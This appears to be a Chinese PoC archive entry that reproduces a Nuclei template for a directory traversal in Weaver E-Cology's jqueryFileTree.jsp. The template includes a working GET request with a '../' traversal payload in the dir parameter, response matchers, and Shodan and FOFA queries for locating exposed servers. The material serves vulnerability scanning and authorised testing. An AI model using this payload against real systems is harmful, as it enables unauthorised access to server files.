---
title: 'ecology-jqueryfiletree-traversal: Weaver E-Cology JqueryFileTree - Directory Traversal'
cve: ''
severity: 中危
type: ''
vendor: weaver
product: E-Cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology-jqueryfiletree-traversal.yaml
biupoc_url: https://poc.biu.life/ti/IGY8TH3NkrZwe4pifh16Ty5iCK0u5lKMscxf95mF_94hfXJYyI2MMWsajxJr2Gblv-g3jj4ignvpQxUlHIRIKbE3oMrxe3e50gGMRGvRpvYYcK1XNDP-2YKJTme3
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-JqueryFileTree.jsp%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/844
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/advisories/GHSA-p739-9479-5wr2
- https://advisories.checkpoint.com/defense/advisories/public/2021/cpai-2017-1178.html/
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_260.html
- https://github.com/SleepingBag945/dddd/releases
---

# ecology-jqueryfiletree-traversal: Weaver E-Cology JqueryFileTree - Directory Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IGY8TH3NkrZwe4pifh16Ty5iCK0u5lKMscxf95mF_94hfXJYyI2MMWsajxJr2Gblv-g3jj4ignvpQxUlHIRIKbE3oMrxe3e50gGMRGvRpvYYcK1XNDP-2YKJTme3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：E-Cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Panwei OA E-Cology jqueryFileTree.jsp directory traversal vulnerability.

## PoC

```yaml
id: ecology-jqueryfiletree-traversal

info:
  name: Weaver E-Cology JqueryFileTree - Directory Traversal
  author: SleepingBag945
  severity: medium
  description: |
    Panwei OA E-Cology jqueryFileTree.jsp directory traversal vulnerability.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/90103c248a2c52bb0a060d0ee95d5a67e4579c3d/docs/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20jqueryFileTree.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md?plain=1#L24
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
    cwe-id: CWE-23
  metadata:
    verified: true
    max-request: 1
    vendor: weaver
    product: e-cology
    shodan-query: ecology_JSessionid
    fofa-query: app="泛微-协同办公OA"
  tags: weaver,ecology,traversal,lfr,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/hrm/hrm_e9/orgChart/js/jquery/plugins/jqueryFileTree/connectors/jqueryFileTree.jsp?dir=/page/resource/userfile/../../"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "'index.jsp','"
          - "重命名"
          - "新建目录"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450220074f8dbba3da5004ba081c5d8509635f6a5a390aba1a70e6804d554855b697b5022100feebe7a0a60280d7d7844e83dceb4c5d6dee68cbdd3c655ba910d7e49bec61e5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ecology-jqueryfiletree-traversal-weaver-e-cology-jqueryfiletree-directory-traversal.yaml`](../../pocs/2025/2025_ecology-jqueryfiletree-traversal-weaver-e-cology-jqueryfiletree-directory-traversal.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology-jqueryfiletree-traversal.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-JqueryFileTree.jsp%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/844
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/advisories/GHSA-p739-9479-5wr2
- https://advisories.checkpoint.com/defense/advisories/public/2021/cpai-2017-1178.html/
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_260.html
- https://github.com/SleepingBag945/dddd/releases
